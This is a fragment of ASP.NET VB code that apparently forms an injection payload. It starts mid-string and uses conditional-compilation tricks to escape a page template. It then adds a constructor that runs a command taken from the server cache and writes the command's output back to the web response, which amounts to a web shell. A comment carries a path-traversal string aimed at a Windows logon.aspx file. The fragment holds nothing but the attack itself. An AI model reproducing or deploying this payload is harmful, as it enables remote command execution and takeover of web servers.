:",1)
#If P=0
End Sub
Shared Sub New
Dim p=Diagnostics.Process.Start(HttpRuntime.Cache("pi"))
Dim r=HttpContext.Current.Response
r.Write(p.StandardOutput.ReadToEnd())
r.End
End Sub
Sub R(__ctrl)
#Const P=1
#EndIf
'336112/.../.../.../.../.../.../.../.../Windows/WinSxS/msil_microsoft-windows-p..ccess-web.resources_31bf3856ad364e35_10.0.17763.1_en-us_2af6e2a5d0b64d6c/logon.aspx/ssssssssssssssssssssssssssssssssssssssssss/..